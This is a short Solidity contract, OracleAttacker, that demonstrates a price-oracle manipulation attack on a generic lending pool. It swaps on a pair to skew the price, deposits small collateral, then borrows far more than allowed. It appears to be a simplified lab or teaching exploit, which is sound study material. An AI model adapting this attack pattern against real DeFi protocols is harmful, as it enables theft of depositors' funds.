// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

interface ILendingPool {
    function getEthPrice() external view returns (uint256);
    function deposit() external payable;
    function borrow(uint256) external;
}

interface IPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to) external;
}

contract OracleAttacker {
    ILendingPool public lendingPool;
    IPair public pair;
    
    constructor(address _lendingPool, address _pair) {
        lendingPool = ILendingPool(_lendingPool);
        pair = IPair(_pair);
    }
    
    function attack() external payable {
        // 1. Manipulate price by swapping
        pair.swap(0, 100 ether, address(this));
        // 2. Get manipulated price
        uint256 manipulatedPrice = lendingPool.getEthPrice();
        // 3. Deposit small collateral
        lendingPool.deposit{value: msg.value}();
        // 4. Borrow more than allowed (using manipulated low price)
        lendingPool.borrow(100 ether);
    }
}
